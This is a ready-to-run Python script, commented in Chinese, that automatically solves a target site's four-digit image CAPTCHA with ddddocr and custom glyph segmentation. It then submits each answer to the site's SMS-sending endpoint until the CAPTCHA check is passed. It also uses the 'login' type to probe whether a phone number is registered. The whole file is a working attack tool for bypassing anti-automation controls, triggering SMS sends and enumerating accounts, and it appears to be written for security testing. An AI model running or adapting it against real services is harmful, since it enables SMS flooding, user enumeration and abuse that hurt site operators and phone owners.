#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
4 位纯色数字图形验证码 -> ddddocr 离线识别 -> /api/v1/sendsms 过码判定
用法：改 BASE / MOBILE / TYPE 后直接跑；只用标准库 + numpy + Pillow + ddddocr。
依赖：pip install ddddocr numpy pillow  （若环境缺 cv2，可放一个空壳 cv2.py 到 sys.path 前）
注意：必须 --noproxy '*' 直连，否则本地代理会改源 IP / 按 Host 分流，导致假阴性。
"""
import sys, os, json, base64, random, string, subprocess, time
from collections import Counter

import numpy as np
from PIL import Image
import ddddocr

# ===== 按目标改这三处 =====
BASE   = "https://<HOST>"          # 例：https://api.example.com
MOBILE = "13800138000"
TYPE   = "login"                   # login 探测注册状态 / register 走注册发送
ROUNDS = 6                         # 最多取几轮码（实测 6 轮内必过一次）
SLEEP  = 2.5
# =========================

UA = os.environ.get("ARTEX_UA", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36")
WD = os.path.dirname(os.path.abspath(__file__))
STAMP = time.strftime("%Y%m%d_%H%M%S")

beta = ddddocr.DdddOcr(show_ad=False, beta=True)
dflt = ddddocr.DdddOcr(show_ad=False)

# 易混字符归一（OCR 常见误判，按纯数字答案兜底）
NORM = str.maketrans({'o': '0', 'O': '0', 'i': '1', 'l': '1', 'I': '1',
                      'z': '2', 'Z': '2', 's': '5', 'S': '5',
                      'b': '6', 'B': '8', 'g': '9', 'q': '9',
                      '。': '0', '>': '7', '-': '4', ' ': ''})


def curl(url, data=None):
    cmd = ["curl", "-s", "--noproxy", "*", "-m", "25", "-A", UA,
           "-w", "\n__HTTP:%{http_code}"]
    if data is not None:
        cmd += ["-X", "POST", "-H", "Content-Type: application/x-www-form-urlencoded",
                "--data", data]
    p = subprocess.run(cmd + [url], capture_output=True)
    raw = p.stdout
    i = raw.rfind(b"\n__HTTP:")
    code = raw[i + 8:].strip().decode() if i >= 0 else "?"
    body = raw[:i] if i >= 0 else raw
    return code, body


def glyph_extract(img):
    """纯色字符切分：按精确 RGB 聚类，保留紧凑色块（宽4~18 高6~26 填充>=0.22）。"""
    a = np.array(img.convert('RGB')).astype(int)
    white = (a.min(axis=2) >= 245)
    cols = Counter(map(tuple, a[~white]))
    out = []
    for col, n in cols.items():
        mm = np.all(a == np.array(col), axis=2)
        ys, xs = np.nonzero(mm)
        w = xs.max() - xs.min() + 1
        h = ys.max() - ys.min() + 1
        fill = n / (w * h)
        if n >= 12 and 4 <= w <= 18 and 6 <= h <= 26 and fill >= 0.22:
            out.append((int(xs.min()), int(ys.min()), mm))
    out.sort(key=lambda t: t[0])
    return out


def ocr_image(path):
    img = Image.open(path).convert('RGB')
    gl = glyph_extract(img)
    per = []
    for x0, y0, mm in gl:
        ys, xs = np.nonzero(mm)
        sub = mm[ys.min():ys.max() + 1, xs.min():xs.max() + 1]
        gi = Image.fromarray(np.where(sub, 0, 255).astype('uint8'))
        gi = gi.resize((gi.width * 12, gi.height * 12), Image.LANCZOS)
        canvas = Image.new('L', (200, 200), 255)
        canvas.paste(gi, ((200 - gi.width) // 2, (200 - gi.height) // 2))
        cp = os.path.join(WD, "g.png")
        canvas.save(cp)
        raw = open(cp, 'rb').read()
        try:
            b = beta.classification(raw)
        except Exception:
            b = 'E'
        try:
            d = dflt.classification(raw)
        except Exception:
            d = 'E'
        per.append((b, d))

    # 整行去噪图（只保留字符像素），放大 8 倍再识别，作为第二/第三意见
    m = np.zeros(np.array(img).shape[:2], bool)
    for x0, y0, mm in gl:
        m |= mm
    line = Image.fromarray(np.where(m, 0, 255).astype('uint8'))
    line = line.resize((line.width * 8, line.height * 8), Image.LANCZOS)
    lp = os.path.join(WD, "line.png")
    line.save(lp)
    lraw = open(lp, 'rb').read()
    try:
        lb = beta.classification(lraw)
    except Exception:
        lb = ''
    try:
        ld = dflt.classification(lraw)
    except Exception:
        ld = ''
    try:
        nr = dflt.classification(img.tobytes())  # 某些版本支持 bytes；不支持则忽略
    except Exception:
        nr = ''

    # 投票：逐字双模型一致 > 整行双模型一致 > 整行 beta > 逐字 beta > 兜底
    if len(per) == 4 and all(b == d and len(b) == 1 for b, d in per):
        cand, why = ''.join(b for b, d in per), 'perglyph-consensus'
    elif len(lb) == 4 and len(ld) == 4 and lb.lower() == ld.lower():
        cand, why = lb, 'line-consensus'
    elif len(lb) == 4:
        cand, why = lb, 'line-beta'
    elif len(per) == 4 and all(len(b) == 1 for b, d in per):
        cand, why = ''.join(b for b, d in per), 'perglyph-beta'
    else:
        cand, why = (lb or ''.join(b for b, d in per)), 'fallback'
    return cand, why, per, (lb, ld), len(gl)


def main():
    rounds = []
    for r in range(ROUNDS):
        rid = ''.join(random.choices(string.ascii_lowercase + string.digits, k=6))
        url = f"{BASE}/api/Exhibitionhall/otherCaptchaByRedis?phone={MOBILE}&rand_id={rid}"
        code, body = curl(url)
        base = f"r{r}_{STAMP}"
        open(os.path.join(WD, base + ".json"), 'wb').write(body)
        try:
            j = json.loads(body)
            uri = j["data"]["image"]
            rid_srv = j["data"]["rand_id"]      # 以服务端回显的 rand_id 为准
            raw = base64.b64decode(uri.split(",", 1)[1])
        except Exception as e:
            print(f"[{r}] captcha parse err {e} http={code} body={body[:200]!r}", flush=True)
            rounds.append({"round": r, "error": str(e), "http": code})
            break

        png = os.path.join(WD, base + ".png")
        open(png, 'wb').write(raw)
        ans, why, per, (lb, ld), ng = ocr_image(png)
        nans = ans.translate(NORM)
        print(f"[{r}] rid={rid_srv} glyphs={ng} per={per} line=({lb!r},{ld!r}) "
              f"-> {ans!r} norm={nans!r} ({why})", flush=True)
        if len(nans) != 4 or not nans.isdigit():
            print("     skip send: not 4 digits", flush=True)
            continue

        form = f"mobile={MOBILE}&type={TYPE}&sms_verification_code={nans}&rand_id={rid_srv}"
        c2, b2 = curl(f"{BASE}/api/v1/sendsms", data=form)
        txt = b2.decode('utf-8', 'replace')
        print(f"     sendsms http={c2} resp={txt[:500]}", flush=True)
        open(os.path.join(WD, base + ".sendsms.txt"), 'w').write(
            f"rid={rid_srv}\nper={per}\nline={lb!r},{ld!r}\ncand={nans} why={why}\nHTTP {c2}\n{txt}\n")
        rounds.append({"round": r, "rid": rid_srv, "cand": nans, "why": why,
                       "per": [list(x) for x in per], "line": [lb, ld],
                       "http": c2, "resp": txt})

        # 判据：错误文案消失即代表图形码这道控制已被穿过（进入业务分支）
        if "图形验证码错误" not in txt and "图形验证码已失效" not in txt:
            print(">>> CAPTCHA PASSED / business branch reached", flush=True)
            break
        time.sleep(SLEEP)

    json.dump(rounds, open(os.path.join(WD, f"runs_{STAMP}.json"), 'w'),
              ensure_ascii=False, indent=1)


if __name__ == '__main__':
    main()
